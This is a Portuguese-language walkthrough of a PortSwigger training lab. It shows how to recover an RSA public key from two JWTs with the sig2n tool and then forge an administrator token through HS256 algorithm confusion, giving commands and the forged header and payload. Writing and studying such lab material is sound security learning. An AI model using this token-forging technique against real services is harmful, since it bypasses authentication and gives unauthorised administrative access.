# Lab 08 — JWT Authentication Bypass via Algorithm Confusion Without Exposed Key

**Nível:** Expert
**URL:** https://portswigger.net/web-security/jwt/algorithm-confusion/lab-jwt-authentication-bypass-via-algorithm-confusion-with-no-exposed-key
**Categoria:** JWT

## Objetivo
Derivar matematicamente a chave pública RSA a partir de dois JWTs válidos (sem endpoint `/jwks.json`), usar algorithm confusion e acessar o painel admin para deletar Carlos.

## Vulnerabilidade
Mesmo sem o servidor expor `/jwks.json`, a chave pública RSA pode ser recuperada matematicamente a partir de dois tokens assinados com a mesma chave privada. Uma vez recuperada, o ataque de algorithm confusion (Lab 07) pode ser aplicado.

## Credenciais
- Conta própria: `wiener:peter`

## Passos para resolver

**Parte 1 — Coletar dois tokens**:
1. Fazer login com `wiener:peter` e capturar o cookie JWT (Token 1)
2. Fazer logout e login novamente, capturar novo JWT (Token 2)
   > Importante: ambos os tokens devem ser assinados com a mesma chave privada (mesma sessão do servidor)

**Parte 2 — Recuperar a chave pública**:
3. Executar a ferramenta `sig2n` do PortSwigger com os dois tokens:
   ```bash
   docker run --rm -it portswigger/sig2n TOKEN_1 TOKEN_2
   ```
4. A ferramenta gera valores candidatos de `n` (módulo RSA) e chaves nos formatos X.509 e PKCS1
5. Para cada chave candidata, testar substituindo no cookie e acessando `/my-account`
6. A chave que retorna `200` (em vez de erro) é a chave pública correta

**Parte 3 — Configurar e forjar**:
7. Copiar o valor Base64 do X.509 correto para o JWT Editor Keys (criar chave simétrica com `k` = base64 do X.509)
8. Modificar o JWT:
   - Header: `{"alg": "HS256"}`
   - Payload: `{"sub": "administrator"}`
9. Assinar com a chave simétrica derivada
10. Acessar `/admin` e deletar Carlos

## Payload / Exploit
```bash
# Recuperação da chave pública via sig2n
docker run --rm -it portswigger/sig2n \
  eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiJ3aWVuZXIifQ.ASSINATURA_1 \
  eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiJ3aWVuZXIifQ.ASSINATURA_2
```

```
// Saída esperada do sig2n:
// Valores candidatos de n (pode haver mais de um)
// Chaves em formato X.509 (Base64)
// Chaves em formato PKCS1
```

```json
// JWT forjado após identificar a chave correta
// Header
{"alg": "HS256"}
// Payload
{"sub": "administrator"}
// Assinado com HMAC-SHA256(token, Base64(chave_publica_X509))
```

## Por que funciona
Em RSA, a chave privada e a chave pública compartilham o mesmo módulo `n`. Dado dois pares `(mensagem, assinatura)` com a mesma chave privada, é matematicamente possível calcular candidatos para `n` usando o algoritmo de Euclides generalizado sobre os valores de assinatura — isso é o que `sig2n` implementa. Uma vez com `n` (e `e=65537` como expoente público padrão), a chave pública está completa. O restante do ataque é idêntico ao Lab 07: usar a chave pública como secret HMAC para assinar um JWT com `alg: HS256`.
